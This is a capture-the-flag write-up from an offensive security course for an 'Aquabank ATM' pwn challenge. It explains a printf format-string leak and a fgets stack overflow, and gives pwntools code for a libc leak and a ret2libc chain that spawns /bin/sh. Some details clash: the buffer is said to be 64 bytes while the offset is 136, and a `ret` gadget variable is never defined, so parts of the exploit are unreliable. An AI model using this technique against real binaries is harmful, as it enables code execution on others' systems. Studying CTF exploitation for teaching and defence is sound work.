# Aquabank ATM

**Category:** pwn / format-string leak + ret2libc · **Course:** Offensive Security (PoliTo)

## Challenge

An ATM menu with a "customer note" feature and a "withdraw" flow. Setting a note stores attacker input, printing it runs `printf(note)` (format-string bug), and the withdraw flow reads a "memo" into a small stack buffer. The target libc is provided.

## Vulnerability

Two bugs, combined:

1. **Format string** — `print_note()` calls `printf(note)` directly on user-controlled data, giving an arbitrary stack read to leak a libc address.
2. **Stack overflow** — `withdraw()` does `fgets(memo, 256, stdin)` into `char memo[64]`, no canary, so the memo field overflows the saved return address.

Leak with the first, then ret2libc with the second.

## Exploitation

**Stage 1 — leak:** set the customer note to `%3$p`, print it, and parse the value. Positional slot `3` holds a pointer a fixed distance from `write`, so the libc base is `leak - write - 20`.

```python
# menu: 1) set note, 2) print note
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'Type your customer note: ', b'%3$p')
p.sendlineafter(b'> ', b'2')
leak = int(p.recvline().strip(), 16)
libc.address = leak - libc.sym['write'] - 20
```

**Stage 2 — pwn:** overflow the withdraw memo (offset **136**) with a ret2libc chain.

```python
rop    = ROP(libc)
rdi    = rop.find_gadget(['pop rdi', 'ret'])[0]
binish = next(libc.search(b'/bin/sh\x00'))
system = libc.sym['system']

payload = flat(
    b"A" * 136,
    p64(ret),                 # 0x40101a, bare ret for 16-byte alignment
    p64(rdi),
    p64(binish),
    p64(system),
)
p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'From account: ', b'c')
p.sendlineafter(b'Amount: ', b'3')
p.sendlineafter(b'Withdrawal memo (be brief):', payload)
```

## Files

- `main.c` — challenge source
- `aquabank-atm` — compiled challenge binary
- `libc.so.6` — target libc (needed so the exploit's offsets match)
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
